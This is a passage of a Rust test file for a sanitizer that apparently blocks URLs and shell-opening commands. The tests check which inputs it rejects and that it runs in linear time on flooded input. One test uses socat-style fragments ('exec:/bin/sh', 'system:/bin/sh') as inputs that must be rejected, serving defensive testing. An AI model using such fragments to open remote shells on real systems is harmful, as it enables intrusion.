        r#"{"note":"http: use port 80. See the manual, chapter 2.b"}"#,
        "if (location.protocol === 'https:') a.b.c()",
    ] {
        assert!(
            PassiveOnlySanitizer::sanitize(benign, SHOP_ORIGIN).is_ok(),
            "benign text must keep passing: {benign:?}"
        );
    }
    // Every unit reaches the look-ahead for the rest of the authority.
    for unit in ["http:;", "http:a", "(http:", "(http:;http:", "\"http:'http:", "https:a,", "https:é.,"] {
        let flood = unit.repeat(200_000 / unit.len());
        let started = std::time::Instant::now();
        assert!(PassiveOnlySanitizer::sanitize(&flood, SHOP_ORIGIN).is_ok(), "{unit:?}");
        assert!(started.elapsed().as_secs() < 5, "{unit:?} took {:?}", started.elapsed());
    }
}

#[test]
fn test_sanitizer_stays_linear_for_socat_and_open_brackets() {
    // `socat` is judged by its whole segment, and only by that.
    let padding = "socat ".repeat(1_000);
    for (text, passes) in [
        (format!("exec:/bin/sh {padding}"), false),
        (format!("{padding} system:/bin/sh"), false),
        (format!("{padding}; exec: none"), true),
        (format!("exec: none | {padding}"), true),
    ] {
        assert_eq!(PassiveOnlySanitizer::sanitize(&text, TEST_ORIGIN).is_ok(), passes, "{text}");
    }
    // A bracketed host ends at its bracket, or at what ends any other host.
    for (text, passes) in [
        ("//[2001:db8::1]/x", false),
        ("//[2001:db8::1", false),
        ("//[2001:db8::1 ]", false),
        ("http://[2001:db8::1]:80/x", false),
        ("//[a]", true),
        ("//[a b]:1", true),
        ("//[ ]", true),
    ] {
        assert_eq!(PassiveOnlySanitizer::sanitize(text, TEST_ORIGIN).is_ok(), passes, "{text:?}");
    }
    for (unit, len) in [("//[", 1_200_000), ("socat ", 400_000)] {
        let flood = unit.repeat(len / unit.len());
        let started = std::time::Instant::now();
        assert!(PassiveOnlySanitizer::sanitize(&flood, TEST_ORIGIN).is_ok(), "{unit:?}");
        assert!(started.elapsed().as_secs() < 5, "{unit:?} took {:?}", started.elapsed());
    }
}
